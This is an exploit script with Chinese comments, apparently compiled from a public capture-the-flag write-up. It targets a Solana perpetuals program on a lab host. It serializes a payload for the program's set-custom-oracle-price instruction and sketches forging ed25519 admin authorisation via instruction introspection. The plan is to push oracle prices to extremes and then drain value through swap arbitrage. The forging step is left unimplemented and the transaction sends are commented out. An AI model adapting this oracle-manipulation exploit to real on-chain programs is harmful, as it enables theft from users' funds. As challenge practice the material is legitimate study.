#!/usr/bin/env python3
# perpetual / RW-Solana 利用脚本（据公开题解整理，占位处需按现场替换）
import json
import struct
import sys
import time
import urllib.request

from pwn import *
from solders.pubkey import Pubkey

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.10.10.100"
RPC = f"http://{HOST}:8899"
METRICS = f"http://{HOST}:8080/metrics"

PROGRAM_ID = Pubkey.from_string("Bmr31xzZYYVUdoHmAJL1DAp2anaitW8Tw9YfASS94MKJ")

IX_SET_CUSTOM_ORACLE_PRICE = bytes([0xEF, 0x2B, 0x41, 0x94, 0xE1, 0x85, 0x6D, 0x9C])
IX_SWAP = bytes([0xF8, 0xC6, 0x9E, 0x91, 0xE1, 0x75, 0x87, 0xC8])


def forge_ed25519_pair():
    """伪造一对 ed25519 密钥/签名，用于绕过 admin 签名校验（instruction introspection 指向 real_ix）"""
    # 公开题解里的实现：生成合法 keypair + 用 fake_ix 内的 index 字段指向 real_ix
    raise NotImplementedError("见公开题解原文 forge_ed25519_pair 实现")


def serialize_params(custody, price, expo, conf, ema, publish_time):
    """拼 IX_SET_CUSTOM_ORACLE_PRICE 的 payload"""
    return (
        IX_SET_CUSTOM_ORACLE_PRICE
        + bytes(custody)
        + struct.pack("<q", price)
        + struct.pack("<i", expo)
        + struct.pack("<Q", conf)
        + struct.pack("<Q", ema)
        + struct.pack("<q", publish_time)
    )


def read_metrics():
    with urllib.request.urlopen(METRICS) as r:
        txt = r.read().decode()
    out = {}
    for line in txt.splitlines():
        if line.startswith("#") or not line.strip():
            continue
        k, _, v = line.partition(" ")
        out[k] = v
    return out


def main():
    pda, _bump = Pubkey.find_program_address([b"perpetuals"], PROGRAM_ID)
    log.info(f"perp pda = {pda}")

    for expo in (-3, -5, -6, -7):
        log.info(f"[*] expo = {expo}")
        m = read_metrics()
        log.info(f"    custody1={m.get('custody1')} custody2={m.get('custody2')} aum={m.get('aum')}")
        # 1) 用伪造授权把 oracle price 推到极值
        # send_tx(serialize_params(custody, price, expo, conf, ema, publish_time))
        # 2) a2b 套利
        # send_tx(IX_SWAP + ...)
        # 3) b2a 套利
        # send_tx(IX_SWAP + ...)
        time.sleep(1)

    log.success(f"final metrics: {read_metrics()}")


if __name__ == "__main__":
    main()
